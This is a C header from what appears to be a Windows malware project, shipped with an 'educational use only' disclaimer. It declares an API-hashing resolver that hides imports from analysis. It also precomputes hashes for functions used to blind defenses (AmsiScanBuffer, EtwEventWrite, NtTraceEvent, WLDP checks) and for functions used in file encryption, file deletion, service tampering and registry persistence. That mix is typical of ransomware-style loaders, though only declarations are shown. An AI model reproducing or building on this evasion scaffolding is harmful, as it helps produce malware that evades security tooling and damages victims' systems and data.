/*Author: Jahanzaib Ashraf Mir
Kashmir
CSE GRAD W/S in Cybersecurity
Malware Researcher | Cybersecurity Engineer | Hacker
Copyright © 2026. All Rights Reserved.

This educational script and software is designed
strictly for academic research and defensive analysis.
No part of this script may be reproduced, published, distributed, modified,
sold, rebranded, or executed on any unauthorized systems, networks, or servers,
by any means or in any form, without prior written permission of the copyright owner.

Unauthorized use, deployment, or duplication is strictly prohibited and may result
in severe legal action under applicable copyright and computer crime statutes.

THIS SOFTWARE IS PROVIDED "AS IS" FOR EDUCATIONAL PURPOSES ONLY.
The author assumes zero liability and no responsibility for any misuse, damage,
data loss, or illegal activity resulting from the execution of this code.
Execution against non-consenting target systems is strictly illegal.*/

#ifndef RESOLVER_H
#define RESOLVER_H

#include <windows.h>
#include <stdbool.h>

DWORD RslrHash(const char *str);

HMODULE RslrGetModule(DWORD moduleHash);
FARPROC RslrGetExport(HMODULE hModule, DWORD funcHash);
FARPROC RslrResolve(DWORD moduleHash, DWORD funcHash);
HMODULE RslrLoadModule(const WCHAR *dllName);

bool    RslrInit(void);
void    RslrCleanup(void);

extern HMODULE g_rslr_ntdll;
extern HMODULE g_rslr_kernel32;
extern HMODULE g_rslr_advapi32;


/* Module hashes (case-insensitive) */
#define H_MOD_NTDLL                                      0x22D3B5EDu
#define H_MOD_KERNEL32                                   0x7040EE75u
#define H_MOD_KERNELBASE                                 0xA721952Bu
#define H_MOD_ADVAPI32                                   0x67208A49u
#define H_MOD_AMSI                                       0xDAF90FD9u
#define H_MOD_WLDP                                       0xB9286886u
#define H_MOD_USER32                                     0x5A6BD3F3u
#define H_MOD_SHELL32                                    0x0D6501ACu
#define H_MOD_SHLWAPI                                    0xA70D9427u
#define H_MOD_SECHOST                                    0xE8284888u

/* ntdll.dll exports */
#define H_FN_ETWEVENTWRITE                               0x24A8D022u
#define H_FN_NTQUERYINFORMATIONPROCESS                   0xD034FC62u
#define H_FN_NTSETINFORMATIONPROCESS                     0xBB7A48B8u
#define H_FN_NTALLOCATEVIRTUALMEMORY                     0x6793C34Cu
#define H_FN_NTPROTECTVIRTUALMEMORY                      0x082962C8u
#define H_FN_NTWRITEVIRTUALMEMORY                        0x95F3A792u
#define H_FN_NTCREATEFILE                                0x15A5ECDBu
#define H_FN_NTCLOSE                                     0x8B8E133Du
#define H_FN_NTOPENFILE                                  0xC29C5019u
#define H_FN_NTMAPVIEWOFSECTION                          0x231F196Au
#define H_FN_NTUNMAPVIEWOFSECTION                        0x595014ADu
#define H_FN_NTCREATESECTION                             0xD02E20D0u
#define H_FN_NTDELAYEXECUTION                            0x0A49084Au
#define H_FN_NTTRACEEVENT                                0x1E2085F8u
#define H_FN_LDRLOADDLL                                  0x0307DB23u
#define H_FN_RTLINITUNICODESTRING                        0x29B75F89u

/* kernel32.dll exports */
#define H_FN_LOADLIBRARYA                                0x5FBFF0FBu
#define H_FN_VIRTUALPROTECT                              0x844FF18Du
#define H_FN_VIRTUALALLOC                                0x382C0F97u
#define H_FN_VIRTUALFREE                                 0x668FCF2Eu
#define H_FN_CREATEFILEA                                 0xEB96C5FAu
#define H_FN_WRITEFILE                                   0x663CECB0u
#define H_FN_READFILE                                    0x71019921u
#define H_FN_CLOSEHANDLE                                 0x3870CA07u
#define H_FN_GETLASTERROR                                0x2082EAE3u
#define H_FN_GETCURRENTPROCESS                           0xCA8D7527u
#define H_FN_GETPROCESSHEAP                              0xC6580D02u
#define H_FN_HEAPALLOC                                   0x1FFD670Eu
#define H_FN_HEAPFREE                                    0x374893C5u
#define H_FN_DEVICEIOCONTROL                             0x059440CEu
#define H_FN_CREATEPROCESSA                              0xAEB52E19u
#define H_FN_WAITFORSINGLEOBJECT                         0xECCDA1BAu
#define H_FN_GETMODULEFILENAMEA                          0x13B8A14Du
#define H_FN_CREATETOOLHELP32SNAPSHOT                    0x66851295u
#define H_FN_PROCESS32FIRST                              0x9278B871u
#define H_FN_PROCESS32NEXT                               0x90177F28u
#define H_FN_ADDVECTOREDEXCEPTIONHANDLER                 0x37D1F0D7u
#define H_FN_REMOVEVECTOREDEXCEPTIONHANDLER              0xC88FFB7Cu
#define H_FN_GETFILEATTRIBUTESA                          0xCC9C6CCDu
#define H_FN_MOVEFILEEXA                                 0xB96B81BAu
#define H_FN_DELETEFILEA                                 0x1CD88719u
#define H_FN_SETFILEATTRIBUTESA                          0xF5A60659u
#define H_FN_GETFILESIZE                                 0x7891C520u
#define H_FN_GETTEMPPATHA                                0x9EF979E9u
#define H_FN_WIDECHARTOMULTIBYTE                         0xE65D31CEu
#define H_FN_MULTIBYTETOWIDECHAR                         0xE2FDDA8Eu
#define H_FN_GETENVIRONMENTVARIABLEA                     0x87889701u
#define H_FN_GETCURRENTDIRECTORYA                        0x2CED73DEu
#define H_FN_GETTICKCOUNT                                0x41AD16B9u
#define H_FN_FINDFIRSTFILEEXW                            0xD08F4762u
#define H_FN_FINDNEXTFILEW                               0xF3B43C5Cu
#define H_FN_FINDCLOSE                                   0xB4E7451Cu
#define H_FN_CREATEFILEW                                 0xEB96C610u
#define H_FN_CREATETHREAD                                0x7F08F451u
#define H_FN_SETFILEINFORMATIONBYHANDLE                  0xFAA144FEu
#define H_FN_GETMODULEFILENAMEW                          0x13B8A163u

/* advapi32.dll exports */
#define H_FN_REGCREATEKEYEXA                             0x46CEB39Eu
#define H_FN_REGSETVALUEEXA                              0x345872EAu
#define H_FN_REGOPENKEYEXA                               0x074A975Cu
#define H_FN_REGCLOSEKEY                                 0x736B3702u
#define H_FN_OPENSCMANAGERA                              0xBAEF4789u
#define H_FN_OPENSERVICEA                                0x7C8058C9u
#define H_FN_CONTROLSERVICE                              0x527A0217u
#define H_FN_CHANGESERVICECONFIGA                        0x77A04A73u
#define H_FN_DELETESERVICE                               0x94EDC169u
#define H_FN_CLOSESERVICEHANDLE                          0x2517FE78u
#define H_FN_CRYPTACQUIRECONTEXTA                        0x9FE6F447u
#define H_FN_CRYPTGENRANDOM                              0x954A41D2u
#define H_FN_CRYPTRELEASECONTEXT                         0x10D332FDu
#define H_FN_CRYPTIMPORTKEY                              0xBF225DDBu
#define H_FN_CRYPTENCRYPT                                0x402B4EBCu
#define H_FN_CRYPTDESTROYKEY                             0x30BCB82Au
#define H_FN_CRYPTCREATEHASH                             0x78B29A6Fu
#define H_FN_CRYPTDESTROYHASH                            0x485206E5u
#define H_FN_CRYPTGETHASHPARAM                           0x4086FD4Cu
#define H_FN_CRYPTHASHDATA                               0x4625D495u
#define H_FN_CRYPTDUPLICATEKEY                           0xD97195BBu
#define H_FN_CRYPTSETKEYPARAM                            0xE2788DFDu
#define H_FN_CRYPTSETHASHPARAM                           0x8BEF5DD8u
#define H_FN_CRYPTDECRYPT                                0xDE32A452u

/* amsi.dll exports */
#define H_FN_AMSISCANBUFFER                              0x29FCD18Eu

/* wldp.dll exports */
#define H_FN_WLDPISCLASSINAPPROVEDLIST                   0x3B0956A2u

/* user32.dll exports */
#define H_FN_MESSAGEBOXA                                 0x384F14B4u

/* shell32.dll exports */
#define H_FN_SHGETFOLDERPATHA                            0xA15CE62Au

#endif /* RESOLVER_H */
